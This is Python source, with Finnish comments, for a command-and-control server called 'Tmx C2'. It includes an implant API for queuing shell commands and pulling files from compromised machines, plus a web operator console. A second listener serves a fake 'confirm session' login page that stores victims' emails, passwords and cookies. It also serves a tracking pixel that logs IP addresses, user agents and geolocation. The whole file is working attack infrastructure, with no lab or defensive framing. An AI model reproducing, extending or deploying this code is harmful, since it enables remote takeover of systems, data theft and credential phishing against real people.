"""Tmx C2 — istuntorekisteri, komentojono, tiedostonsiirto ja operaattorikonsoli.

Kaksi erillistä kuuntelijaa samassa prosessissa:
  * C2-portti  (oletus 127.0.0.1:8080) — implanttien API + selainkonsoli
  * phish-portti (oletus 127.0.0.1:8081) — lomakesivu, kirjaa lähetykset
"""

import asyncio
import base64
import ipaddress
import json
import os
import re
import secrets
import sqlite3
import sys
import time
import urllib.parse
import uuid
from pathlib import Path

import aiohttp
from aiohttp import web

C2_BIND = os.environ.get("C2_BIND", "127.0.0.1")
C2_PORT = int(os.environ.get("C2_PORT", "8080"))
PHISH_BIND = os.environ.get("PHISH_BIND", "127.0.0.1")
PHISH_PORT = int(os.environ.get("PHISH_PORT", "8081"))

DB_PATH = Path(os.environ.get("C2_DB", "tmx.db"))
FILES_DIR = Path(os.environ.get("C2_FILES", "received"))
POLL_TIMEOUT = float(os.environ.get("POLL_TIMEOUT", "25"))
POLL_SLEEP = float(os.environ.get("POLL_SLEEP", "0.25"))
STALE_AFTER = float(os.environ.get("STALE_AFTER", "90"))
MAX_UPLOAD = int(os.environ.get("MAX_UPLOAD", str(64 * 1024 * 1024)))
GEO_LOOKUP = os.environ.get("GEO_LOOKUP") == "1"
GEO_URL = os.environ.get("GEO_URL", "https://ipapi.co/{ip}/json/")
GEO_ALLOW_PRIVATE = os.environ.get("GEO_ALLOW_PRIVATE") == "1"
GEO_TTL = float(os.environ.get("GEO_TTL", "3600"))
TRUST_PROXY = os.environ.get("TRUST_PROXY") == "1"

OPERATOR_TOKEN = os.environ.get("C2_OPERATOR_TOKEN") or secrets.token_urlsafe(24)
BOOTSTRAP_KEY = os.environ.get("C2_BOOTSTRAP_KEY") or secrets.token_urlsafe(24)

COMMAND_KINDS = {"shell", "get", "put", "sleep", "exit", "info"}

CONSOLE = r"""<!doctype html>
<html lang="fi"><head><meta charset="utf-8"><title>Tmx console</title>
<style>
 :root { color-scheme: dark; }
 body { margin:0; font:13px/1.45 ui-monospace,SFMono-Regular,Menlo,monospace;
        background:#14161a; color:#d8dee9; display:grid;
        grid-template-columns:290px 1fr; height:100vh; }
 aside { border-right:1px solid #262a31; display:flex; flex-direction:column; min-height:0; }
 header { padding:10px 12px; border-bottom:1px solid #262a31; }
 h1 { margin:0 0 8px; font-size:13px; letter-spacing:.08em; text-transform:uppercase; color:#8b95a5; }
 input, button, textarea { font:inherit; color:inherit; background:#1b1e24;
        border:1px solid #2c313a; border-radius:5px; padding:6px 8px; }
 input:focus, textarea:focus { outline:1px solid #4c8dff; }
 button { cursor:pointer; }
 button:hover { border-color:#4c8dff; }
 #token { width:100%; box-sizing:border-box; }
 #sessions { overflow:auto; flex:1; }
 .s { padding:8px 12px; border-bottom:1px solid #1d2027; cursor:pointer; }
 .s:hover { background:#191c22; }
 .s.sel { background:#1d2534; box-shadow:inset 3px 0 #4c8dff; }
 .s .row { display:flex; gap:6px; align-items:center; }
 .dot { width:7px; height:7px; border-radius:50%; background:#5a6270; flex:none; }
 .dot.on { background:#4ec26b; box-shadow:0 0 6px #4ec26b99; }
 .meta { color:#7b8494; font-size:11px; }
 main { display:flex; flex-direction:column; min-width:0; }
 #bar { padding:8px 12px; border-bottom:1px solid #262a31; display:flex; gap:8px; align-items:center; }
 #bar .title { flex:1; overflow:hidden; text-overflow:ellipsis; white-space:nowrap; }
 #out { flex:1; overflow:auto; padding:12px; white-space:pre-wrap; word-break:break-word; }
 .cmd { color:#89b4ff; }
 .err { color:#ff7b72; }
 .sys { color:#7b8494; }
 .res { border-left:2px solid #262a31; padding-left:8px; margin:6px 0; }
 a { color:#7fc8ff; }
 #form { display:flex; gap:8px; padding:10px 12px; border-top:1px solid #262a31; }
 #form input { flex:1; }
</style></head>
<body>
<aside>
  <header>
    <h1>Tmx</h1>
    <input id="token" type="password" placeholder="operator token" autocomplete="off">
    <button id="phish-btn" type="button">kalastusloki</button>
    <button id="hits-btn" type="button">osumaloki</button>
  </header>
  <div id="sessions"></div>
</aside>
<main>
  <div id="bar"><span class="title" id="title">ei istuntoa</span><span class="meta" id="info"></span></div>
  <div id="out"></div>
  <form id="form"><input id="cmd" placeholder="komento — !get /polku, !put <file-id> /polku, !info" autocomplete="off" disabled>
  <button>lähetä</button></form>
</main>
<script>
const $ = (s) => document.querySelector(s);
let token = localStorage.getItem('tmx_token') || '';
let session = null;
let after = 0;
let seen = new Set();

$('#token').value = token;
$('#token').oninput = (e) => {
  token = e.target.value.trim();
  localStorage.setItem('tmx_token', token);
  refreshSessions();
};

function el(tag, cls, text) {
  const n = document.createElement(tag);
  if (cls) n.className = cls;
  if (text !== undefined) n.textContent = text;
  return n;
}

function stamp(ts) {
  return new Date(ts * 1000).toLocaleTimeString('fi-FI');
}

async function api(path, opts = {}) {
  const res = await fetch(path, {
    ...opts,
    headers: { ...(opts.headers || {}), 'Authorization': 'Bearer ' + token },
  });
  if (!res.ok) throw new Error(res.status + ' ' + (await res.text()));
  return res;
}

async function refreshSessions() {
  try {
    const list = await (await api('/api/sessions')).json();
    const box = $('#sessions');
    box.replaceChildren(...list.map((s) => {
      const row = el('div', 's' + (s.id === session ? ' sel' : ''));
      const head = el('div', 'row');
      head.append(el('span', 'dot' + (s.alive ? ' on' : '')), el('span', '', s.label || s.id.slice(0, 8)));
      if (s.queued) head.append(el('span', 'meta', ' · ' + s.queued + ' jonossa'));
      row.append(head, el('div', 'meta',
        s.remote + ' · ' + stamp(s.last_seen) + (s.alive ? '' : ' · ei yhteyttä')));
      row.onclick = () => select(s);
      return row;
    }));
    if (!list.length) box.append(el('div', 'meta', '  ei istuntoja'));
  } catch (e) {
    $('#sessions').replaceChildren(el('div', 'meta', '  ' + e.message));
  }
}

function select(s) {
  if (session !== s.id) {
    session = s.id;
    after = 0;
    seen = new Set();
    $('#out').replaceChildren();
    $('#cmd').disabled = false;
    print('sys', '— istunto ' + (s.label || s.id) + ' —');
  }
  $('#title').textContent = s.label || s.id;
  $('#info').textContent = s.id.slice(0, 8);
  refreshSessions();
}

function print(cls, text) {
  const out = $('#out');
  const node = el('div', cls, text);
  out.append(node);
  out.scrollTop = out.scrollHeight;
}

async function pollResults() {
  if (!session) return;
  try {
    const rows = await (await api(
      '/api/results?session=' + encodeURIComponent(session) + '&after=' + after)).json();
    for (const r of rows) {
      after = Math.max(after, r.id);
      if (seen.has(r.id)) continue;
      seen.add(r.id);
      const box = el('div', 'res');
      box.append(el('div', 'cmd', '[cmd ' + r.cmd_id + '] paluukoodi ' + r.status));
      if (r.stdout) box.append(el('pre', '', r.stdout));
      if (r.stderr) box.append(el('pre', 'err', r.stderr));
      if (r.truncated) box.append(el('div', 'sys', '(tuloste leikattu)'));
      for (const f of r.files) {
        const a = el('a', '', 'lataa ' + f.name + ' (' + f.size + ' B)');
        a.href = '/api/file/' + f.id + '?token=' + encodeURIComponent(token);
        box.append(a, el('br'));
      }
      $('#out').append(box);
      $('#out').scrollTop = $('#out').scrollHeight;
    }
  } catch (e) {
    print('err', e.message);
  }
}

async function send(ev) {
  ev.preventDefault();
  const raw = $('#cmd').value.trim();
  if (!raw || !session) return;
  $('#cmd').value = '';
  let kind = 'shell', arg = raw;
  if (raw.startsWith('!get ')) { kind = 'get'; arg = raw.slice(5).trim(); }
  else if (raw.startsWith('!put ')) { kind = 'put'; arg = raw.slice(5).trim(); }
  else if (raw === '!info') { kind = 'info'; arg = ''; }
  print('cmd', '> ' + raw);
  try {
    await api('/api/command', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ session, kind, arg }),
    });
  } catch (e) {
    print('err', e.message);
  }
}

async function showPhish() {
  try {
    const rows = await (await api('/api/phish')).json();
    print('sys', '— kalastusloki (' + rows.length + ') —');
    for (const r of rows.reverse()) {
      print('cmd', r.ts + '  ' + r.ip + '  ' + (r.username || '?') + ' / ' + (r.password || '?'));
    }
  } catch (e) {
    print('err', e.message);
  }
}

async function showHits() {
  try {
    const rows = await (await api('/api/hits')).json();
    print('sys', '— osumaloki (' + rows.length + ') —');
    for (const r of rows.reverse()) {
      const g = r.geo || {};
      const where = [g.city, g.country_code, g.org || g.asn].filter(Boolean).join(' · ') || 'ei geo-tietoa';
      print('cmd', r.ts + '  ' + r.ip + '  ' + where + (r.label ? '  c=' + r.label : ''));
      print('meta', '   ' + (r.ua || '').slice(0, 110));
    }
  } catch (e) {
    print('err', e.message);
  }
}

$('#phish-btn').onclick = showPhish;
$('#hits-btn').onclick = showHits;
$('#form').onsubmit = send;
refreshSessions();
setInterval(refreshSessions, 2000);
setInterval(pollResults, 1000);
</script>
</body></html>"""

PHISH_PAGE = """<!doctype html>
<html lang="fi"><head><meta charset="utf-8"><title>Vahvista istunto</title>
<style>
 body { background:#f0f0f0; display:flex; justify-content:center; align-items:center;
        height:100vh; margin:0; font-family:system-ui,sans-serif; }
 .box { background:#fff; padding:28px 32px; border-radius:12px;
        box-shadow:0 2px 12px #0002; width:320px; }
 h2 { margin:0 0 6px; font-size:18px; }
 p { color:#555; font-size:13px; margin:0; }
 label { display:block; font-size:12px; color:#555; margin:14px 0 4px; }
 input { width:100%; box-sizing:border-box; padding:9px; border:1px solid #ccc;
         border-radius:6px; font-size:14px; }
 button { width:100%; margin-top:18px; padding:10px; border:0; border-radius:6px;
          background:#1a73e8; color:#fff; font-size:14px; cursor:pointer; }
</style></head>
<body><div class="box">
  <h2>Vahvista istunto</h2>
  <p>Yhteys katkesi. Kirjaudu sisään jatkaaksesi.</p>
  <form method="post" action="/">
    <label for="u">Sähköposti</label>
    <input id="u" name="username" autocomplete="username">
    <label for="p">Salasana</label>
    <input id="p" name="password" type="password" autocomplete="current-password">
    <button type="submit">Jatka</button>
  </form>
</div></body></html>"""

PHISH_DONE = """<!doctype html>
<html lang="fi"><head><meta charset="utf-8"><title>Valmis</title></head>
<body style="font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0">
  <p>Istunto vahvistettu.</p>
</body></html>"""


SCHEMA = """
CREATE TABLE IF NOT EXISTS sessions (
    id TEXT PRIMARY KEY,
    token TEXT NOT NULL,
    label TEXT,
    device TEXT,
    created REAL NOT NULL,
    last_seen REAL NOT NULL,
    remote TEXT
);
CREATE TABLE IF NOT EXISTS commands (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    session TEXT NOT NULL,
    kind TEXT NOT NULL,
    arg TEXT,
    state TEXT NOT NULL DEFAULT 'queued',
    created REAL NOT NULL,
    delivered REAL
);
CREATE TABLE IF NOT EXISTS results (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    cmd_id INTEGER,
    session TEXT NOT NULL,
    status INTEGER,
    stdout TEXT,
    stderr TEXT,
    truncated INTEGER,
    files TEXT,
    created REAL NOT NULL
);
CREATE TABLE IF NOT EXISTS files (
    id TEXT PRIMARY KEY,
    session TEXT NOT NULL,
    name TEXT NOT NULL,
    size INTEGER NOT NULL,
    path TEXT NOT NULL,
    created REAL NOT NULL
);
CREATE TABLE IF NOT EXISTS hits (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    ts TEXT,
    ip TEXT,
    ua TEXT,
    referer TEXT,
    label TEXT,
    path TEXT,
    geo TEXT
);
CREATE TABLE IF NOT EXISTS geo_cache (
    ip TEXT PRIMARY KEY,
    data TEXT,
    fetched REAL
);
CREATE TABLE IF NOT EXISTS phish (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    ts TEXT,
    ip TEXT,
    ua TEXT,
    referer TEXT,
    username TEXT,
    password TEXT,
    cookies TEXT
);
"""


class Store:
    def __init__(self, path: Path):
        self.db = sqlite3.connect(path, check_same_thread=False)
        self.db.row_factory = sqlite3.Row
        self.db.executescript(SCHEMA)
        self.db.commit()

    def register_session(self, label: str, device: dict, remote: str) -> tuple[str, str]:
        session_id = uuid.uuid4().hex
        token = secrets.token_urlsafe(32)
        now = time.time()
        self.db.execute(
            "INSERT INTO sessions (id, token, label, device, created, last_seen, remote)"
            " VALUES (?, ?, ?, ?, ?, ?, ?)",
            (session_id, token, label, json.dumps(device), now, now, remote),
        )
        self.db.commit()
        return session_id, token

    def session(self, session_id: str) -> sqlite3.Row | None:
        return self.db.execute("SELECT * FROM sessions WHERE id = ?", (session_id,)).fetchone()

    def touch(self, session_id: str) -> None:
        self.db.execute("UPDATE sessions SET last_seen = ? WHERE id = ?", (time.time(), session_id))
        self.db.commit()

    def sessions(self) -> list[dict]:
        rows = self.db.execute("SELECT * FROM sessions ORDER BY last_seen DESC").fetchall()
        now = time.time()
        out = []
        for row in rows:
            queued = self.db.execute(
                "SELECT COUNT(*) FROM commands WHERE session = ? AND state = 'queued'", (row["id"],)
            ).fetchone()[0]
            out.append(
                {
                    "id": row["id"],
                    "label": row["label"],
                    "device": json.loads(row["device"] or "{}"),
                    "created": row["created"],
                    "last_seen": row["last_seen"],
                    "remote": row["remote"],
                    "alive": now - row["last_seen"] < STALE_AFTER,
                    "queued": queued,
                }
            )
        return out

    def enqueue(self, session_id: str, kind: str, arg: str) -> int:
        cur = self.db.execute(
            "INSERT INTO commands (session, kind, arg, state, created) VALUES (?, ?, ?, 'queued', ?)",
            (session_id, kind, arg, time.time()),
        )
        self.db.commit()
        return int(cur.lastrowid)

    def take_next(self, session_id: str) -> dict | None:
        row = self.db.execute(
            "SELECT id, kind, arg FROM commands WHERE session = ? AND state = 'queued'"
            " ORDER BY id LIMIT 1",
            (session_id,),
        ).fetchone()
        if row is None:
            return None
        self.db.execute(
            "UPDATE commands SET state = 'delivered', delivered = ? WHERE id = ?",
            (time.time(), row["id"]),
        )
        self.db.commit()
        return {"id": row["id"], "kind": row["kind"], "arg": row["arg"]}

    def add_result(self, record: dict) -> int:
        cur = self.db.execute(
            "INSERT INTO results (cmd_id, session, status, stdout, stderr, truncated, files, created)"
            " VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                record.get("cmd_id"),
                record["session"],
                record.get("status"),
                record.get("stdout", ""),
                record.get("stderr", ""),
                1 if record.get("truncated") else 0,
                json.dumps(record.get("files", [])),
                time.time(),
            ),
        )
        self.db.execute("UPDATE commands SET state = 'done' WHERE id = ?", (record.get("cmd_id"),))
        self.db.commit()
        return int(cur.lastrowid)

    def results(self, session_id: str, after: int) -> list[dict]:
        rows = self.db.execute(
            "SELECT * FROM results WHERE session = ? AND id > ? ORDER BY id LIMIT 200",
            (session_id, after),
        ).fetchall()
        return [
            {
                "id": row["id"],
                "cmd_id": row["cmd_id"],
                "status": row["status"],
                "stdout": row["stdout"],
                "stderr": row["stderr"],
                "truncated": bool(row["truncated"]),
                "files": json.loads(row["files"] or "[]"),
                "created": row["created"],
            }
            for row in rows
        ]

    def add_file(self, session_id: str, name: str, body: bytes, path: str) -> str:
        file_id = uuid.uuid4().hex
        target_dir = FILES_DIR / session_id
        target_dir.mkdir(parents=True, exist_ok=True)
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", Path(name).name) or "file"
        target = target_dir / f"{file_id}-{safe}"
        target.write_bytes(body)
        self.db.execute(
            "INSERT INTO files (id, session, name, size, path, created) VALUES (?, ?, ?, ?, ?, ?)",
            (file_id, session_id, name, len(body), str(target), time.time()),
        )
        self.db.commit()
        return file_id

    def file(self, file_id: str) -> sqlite3.Row | None:
        return self.db.execute("SELECT * FROM files WHERE id = ?", (file_id,)).fetchone()

    def files(self, session_id: str) -> list[dict]:
        rows = self.db.execute(
            "SELECT id, name, size, created FROM files WHERE session = ? ORDER BY created DESC",
            (session_id,),
        ).fetchall()
        return [dict(row) for row in rows]

    def add_hit(self, record: dict) -> None:
        self.db.execute(
            "INSERT INTO hits (ts, ip, ua, referer, label, path, geo)"
            " VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                record.get("ts"),
                record.get("ip"),
                record.get("ua"),
                record.get("referer"),
                record.get("label"),
                record.get("path"),
                json.dumps(record.get("geo") or {}),
            ),
        )
        self.db.commit()

    def hits(self, limit: int = 100) -> list[dict]:
        rows = self.db.execute(
            "SELECT ts, ip, ua, referer, label, path, geo FROM hits ORDER BY id DESC LIMIT ?",
            (limit,),
        ).fetchall()
        out = []
        for row in rows:
            record = dict(row)
            record["geo"] = json.loads(row["geo"] or "{}")
            out.append(record)
        return out

    def geo_get(self, ip: str) -> dict:
        row = self.db.execute("SELECT data, fetched FROM geo_cache WHERE ip = ?", (ip,)).fetchone()
        if row is None or time.time() - row["fetched"] > GEO_TTL:
            return {}
        return json.loads(row["data"])

    def geo_put(self, ip: str, data: dict) -> None:
        self.db.execute(
            "INSERT INTO geo_cache (ip, data, fetched) VALUES (?, ?, ?)"
            " ON CONFLICT(ip) DO UPDATE SET data = excluded.data, fetched = excluded.fetched",
            (ip, json.dumps(data), time.time()),
        )
        self.db.commit()

    def phish_rows(self, limit: int = 100) -> list[dict]:
        rows = self.db.execute(
            "SELECT ts, ip, ua, username, password, referer FROM phish ORDER BY id DESC LIMIT ?",
            (limit,),
        ).fetchall()
        return [dict(row) for row in rows]

    def add_phish(self, record: dict) -> None:
        self.db.execute(
            "INSERT INTO phish (ts, ip, ua, referer, username, password, cookies)"
            " VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                record.get("ts"),
                record.get("ip"),
                record.get("ua"),
                record.get("referer"),
                record.get("username"),
                record.get("password"),
                record.get("cookies"),
            ),
        )
        self.db.commit()


store: Store


def client_ip(request: web.Request) -> str:
    if TRUST_PROXY:
        forwarded = request.headers.get("X-Forwarded-For", "")
        if forwarded:
            return forwarded.split(",")[0].strip()
    return request.remote or "-"


def bearer(request: web.Request) -> str:
    header = request.headers.get("Authorization", "")
    if header.startswith("Bearer "):
        return header[7:]
    return request.query.get("token", "")


def require_operator(request: web.Request) -> None:
    if not secrets.compare_digest(bearer(request), OPERATOR_TOKEN):
        raise web.HTTPUnauthorized(text="unauthorized\n")


def require_session(request: web.Request) -> sqlite3.Row:
    row = store.session(request.query.get("session", "") or request.headers.get("X-Session", ""))
    if row is None or not secrets.compare_digest(bearer(request), row["token"]):
        raise web.HTTPUnauthorized(text="unauthorized\n")
    return row


async def api_register(request: web.Request) -> web.Response:
    if not secrets.compare_digest(
        request.headers.get("X-Bootstrap", ""), BOOTSTRAP_KEY
    ):
        raise web.HTTPUnauthorized(text="bad bootstrap key\n")
    try:
        body = await request.json()
    except json.JSONDecodeError:
        raise web.HTTPBadRequest(text="invalid json\n")
    device = body.get("device") or {}
    label = body.get("label") or device.get("model") or "device"
    session_id, token = store.register_session(str(label)[:80], device, client_ip(request))
    print(f"[+] Uusi istunto: {label} ({session_id[:8]}) ip={request.remote}")
    return web.json_response({"session": session_id, "token": token, "poll_timeout": POLL_TIMEOUT})


async def api_poll(request: web.Request) -> web.Response:
    row = require_session(request)
    store.touch(row["id"])
    deadline = time.monotonic() + POLL_TIMEOUT
    while True:
        # kuollut yhteys ei saa varastaa komentoa
        if request.transport is None or request.transport.is_closing():
            return web.Response(status=499)
        command = store.take_next(row["id"])
        if command is not None:
            print(f"[>] {row['label']}: {command['kind']} {command['arg'] or ''}".rstrip())
            return web.json_response(command)
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            return web.Response(status=204)
        await asyncio.sleep(min(POLL_SLEEP, remaining))


async def api_result(request: web.Request) -> web.Response:
    row = require_session(request)
    try:
        body = await request.json()
    except json.JSONDecodeError:
        raise web.HTTPBadRequest(text="invalid json\n")
    body["session"] = row["id"]
    result_id = store.add_result(body)
    print(
        f"[<] {row['label']}: cmd {body.get('cmd_id')} status {body.get('status')}"
        f" ({len(body.get('stdout') or '')} B)"
    )
    return web.json_response({"id": result_id})


async def api_upload(request: web.Request) -> web.Response:
    row = require_session(request)
    body = await request.read()
    if not body:
        raise web.HTTPBadRequest(text="empty body\n")
    source_path = request.query.get("path", "")
    name = request.query.get("name") or Path(source_path).name or "file"
    file_id = store.add_file(row["id"], name, body, source_path)
    print(f"[+] Tiedosto {name} ({len(body)} B) istunnolta {row['label']}")
    return web.json_response({"id": file_id, "size": len(body)})


def _authorized_for_file(request: web.Request, row: sqlite3.Row) -> bool:
    token = bearer(request)
    if secrets.compare_digest(token, OPERATOR_TOKEN):
        return True
    session = store.session(row["session"])
    return session is not None and secrets.compare_digest(token, session["token"])


async def api_download(request: web.Request) -> web.Response:
    row = store.file(request.match_info["file_id"])
    if row is None:
        raise web.HTTPNotFound(text="no such file\n")
    if not _authorized_for_file(request, row):
        raise web.HTTPUnauthorized(text="unauthorized\n")
    return web.FileResponse(row["path"])


async def api_ping(request: web.Request) -> web.Response:
    row = require_session(request)
    store.touch(row["id"])
    return web.json_response({"ok": True, "session": row["id"], "label": row["label"]})


async def api_sessions(request: web.Request) -> web.Response:
    require_operator(request)
    return web.json_response(store.sessions())


async def api_command(request: web.Request) -> web.Response:
    require_operator(request)
    try:
        body = await request.json()
    except json.JSONDecodeError:
        raise web.HTTPBadRequest(text="invalid json\n")
    session_id = body.get("session", "")
    kind = body.get("kind", "shell")
    arg = body.get("arg", "")
    if store.session(session_id) is None:
        raise web.HTTPNotFound(text="no such session\n")
    if kind not in COMMAND_KINDS:
        raise web.HTTPBadRequest(text=f"unknown kind: {kind}\n")
    command_id = store.enqueue(session_id, kind, arg)
    return web.json_response({"id": command_id})


async def api_results(request: web.Request) -> web.Response:
    require_operator(request)
    session_id = request.query.get("session", "")
    after = int(request.query.get("after", "0"))
    return web.json_response(store.results(session_id, after))


async def api_hits(request: web.Request) -> web.Response:
    require_operator(request)
    return web.json_response(store.hits())


async def api_phish(request: web.Request) -> web.Response:
    require_operator(request)
    return web.json_response(store.phish_rows())


async def api_files(request: web.Request) -> web.Response:
    require_operator(request)
    return web.json_response(store.files(request.query.get("session", "")))


async def index(request: web.Request) -> web.Response:
    return web.Response(text=CONSOLE, content_type="text/html")


def is_public_ip(value: str) -> bool:
    try:
        address = ipaddress.ip_address(value)
    except ValueError:
        return False
    return address.is_global or (GEO_ALLOW_PRIVATE and address.is_private)


async def geo_for(ip: str) -> dict:
    if not GEO_LOOKUP or not is_public_ip(ip):
        return {}
    cached = store.geo_get(ip)
    if cached:
        return cached
    session = app_state.http
    if session is None:
        return {}
    url = GEO_URL.format(ip=urllib.parse.quote(ip))
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=6)) as resp:
            if resp.status != 200:
                return {}
            data = await resp.json(content_type=None)
    except (asyncio.TimeoutError, ValueError, OSError) as exc:
        print(f"[-] Geo-haku epäonnistui ({ip}): {exc}")
        return {}
    geo = {
        key: data.get(key)
        for key in ("city", "region", "country_code", "country_name", "org", "asn", "timezone")
        if data.get(key)
    }
    if geo:
        store.geo_put(ip, geo)
    return geo


class AppState:
    http: aiohttp.ClientSession | None = None


app_state = AppState()

PIXEL = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")

BLANK = """<!doctype html><html lang="fi"><head><meta charset="utf-8">
<title>404</title></head><body style="font-family:sans-serif;margin:10px">
<p>Sivua ei löytynyt.</p></body></html>"""


async def hit(request: web.Request) -> web.Response:
    ip = client_ip(request)
    record = {
        "ts": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "ip": ip,
        "ua": request.headers.get("User-Agent", ""),
        "referer": request.headers.get("Referer", ""),
        "label": request.query.get("c", "")[:40],
        "path": request.path_qs,
        "geo": await geo_for(ip),
    }
    store.add_hit(record)
    where = record["geo"].get("city") or "?"
    print(f"[!] Osuma: {ip} {where} c={record['label'] or '-'}")
    if request.query.get("html") == "1":
        return web.Response(text=BLANK, content_type="text/html")
    return web.Response(body=PIXEL, content_type="image/gif")


async def phish_get(request: web.Request) -> web.Response:
    return web.Response(text=PHISH_PAGE, content_type="text/html")


async def phish_post(request: web.Request) -> web.Response:
    form = await request.post()
    store.add_phish(
        {
            "ts": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
            "ip": client_ip(request),
            "ua": request.headers.get("User-Agent", ""),
            "referer": request.headers.get("Referer", ""),
            "username": form.get("username"),
            "password": form.get("password"),
            "cookies": request.headers.get("Cookie", ""),
        }
    )
    print(f"[!] Lomake: {client_ip(request)} ({form.get('username')})")
    return web.Response(text=PHISH_DONE, content_type="text/html")


def build_c2_app() -> web.Application:
    app = web.Application(client_max_size=MAX_UPLOAD)
    app.router.add_get("/", index)
    app.router.add_post("/api/register", api_register)
    app.router.add_get("/api/poll", api_poll)
    app.router.add_post("/api/result", api_result)
    app.router.add_post("/api/upload", api_upload)
    app.router.add_get("/api/file/{file_id}", api_download)
    app.router.add_get("/api/ping", api_ping)
    app.router.add_get("/api/sessions", api_sessions)
    app.router.add_post("/api/command", api_command)
    app.router.add_get("/api/results", api_results)
    app.router.add_get("/api/files", api_files)
    app.router.add_get("/api/phish", api_phish)
    app.router.add_get("/api/hits", api_hits)
    return app


def build_phish_app() -> web.Application:
    app = web.Application()
    app.router.add_get("/", phish_get)
    app.router.add_post("/", phish_post)
    app.router.add_get("/h", hit)
    app.router.add_get("/p.gif", hit)
    app.router.add_get("/favicon.ico", lambda _: web.Response(status=204))
    return app


async def serve() -> None:
    c2 = web.AppRunner(build_c2_app(), handler_cancellation=True)
    phish = web.AppRunner(build_phish_app(), handler_cancellation=True)
    await c2.setup()
    await phish.setup()
    await web.TCPSite(c2, C2_BIND, C2_PORT).start()
    await web.TCPSite(phish, PHISH_BIND, PHISH_PORT).start()
    session = aiohttp.ClientSession()
    app_state.http = session
    print(f"[+] C2        http://{C2_BIND}:{C2_PORT}/")
    print(f"[+] Phish     http://{PHISH_BIND}:{PHISH_PORT}/")
    print(f"[i] C2_OPERATOR_TOKEN={OPERATOR_TOKEN}")
    print(f"[i] C2_BOOTSTRAP_KEY={BOOTSTRAP_KEY}")
    if GEO_LOOKUP:
        print(f"[i] Geo-haku päällä: {GEO_URL}")
    try:
        await asyncio.Event().wait()
    finally:
        app_state.http = None
        await session.close()


def main() -> int:
    global store
    sys.stdout.reconfigure(line_buffering=True)
    FILES_DIR.mkdir(parents=True, exist_ok=True)
    store = Store(DB_PATH)
    try:
        asyncio.run(serve())
    except KeyboardInterrupt:
        print("\n[+] Sammutetaan")
    except OSError as exc:
        print(f"[-] Käynnistys epäonnistui: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
